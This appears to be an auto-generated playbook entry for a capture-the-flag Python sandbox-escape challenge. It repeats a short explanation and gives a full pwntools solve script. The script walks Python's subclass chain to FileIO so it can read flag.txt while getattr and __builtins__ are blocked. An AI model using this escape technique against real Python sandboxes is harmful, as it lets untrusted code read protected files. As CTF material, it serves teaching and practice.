# src

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AD7637B9F0BE14EA`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: misc/pyjail/src/solve.py
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/misc/pyjail/src/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

getattr and __builtins__ are now blocked. Forced to use MRO subclass chain: tuple → object → _IOBase → _RawIOBase → FileIO FileIO can open files directly without calling the builtin 'open'.

## Concept

getattr and __builtins__ are now blocked. Forced to use MRO subclass chain: tuple → object → _IOBase → _RawIOBase → FileIO FileIO can open files directly without calling the builtin 'open'.

## Objective

Use the documented src script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- src
- miscellaneous
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

getattr and __builtins__ are now blocked. Forced to use MRO subclass chain: tuple → object → _IOBase → _RawIOBase → FileIO FileIO can open files directly without calling the builtin 'open'.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: src

Run the documented src script with challenge-specific values.

```python
import sys as _sys; _argv = _sys.argv[:]
from pwn import *

HOST = _argv[1] if len(_argv) > 1 else '127.0.0.1'
PORT = int(_argv[2]) if len(_argv) > 2 else 4447

context.log_level = 'error'

if HOST == 'LOCAL':
    p = process(['python3', 'pyjail.py'])
else:
    p = remote(HOST, PORT)

p.recvuntil(b'>>> ')

# getattr and __builtins__ are now blocked.
# Forced to use MRO subclass chain:
#   tuple → object → _IOBase → _RawIOBase → FileIO
# FileIO can open files directly without calling the builtin 'open'.
payload = (
    b"[a for a in "
    b"[b for b in "
    b"[c for c in ().__class__.__bases__[0].__subclasses__()"
    b" if c.__name__=='_IOBase'][0].__subclasses__()"
    b" if b.__name__=='_RawIOBase'][0].__subclasses__()"
    b" if a.__name__=='FileIO'][0]('flag.txt').read()"
)
p.sendline(payload)

output = p.recvuntil(b'>>> ', timeout=5).decode()
flag_raw = output.strip().split('\n')[0]

# FileIO returns bytes; repr is b'CHC{...}\n'
import ast
try:
    flag = ast.literal_eval(flag_raw)
    if isinstance(flag, bytes):
        flag = flag.decode().strip()
    else:
        flag = str(flag).strip()
except Exception:
    flag = flag_raw.strip()

print('[+] Flag:', flag)
p.close()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `misc/pyjail/src/solve.py`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/misc/pyjail/src/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
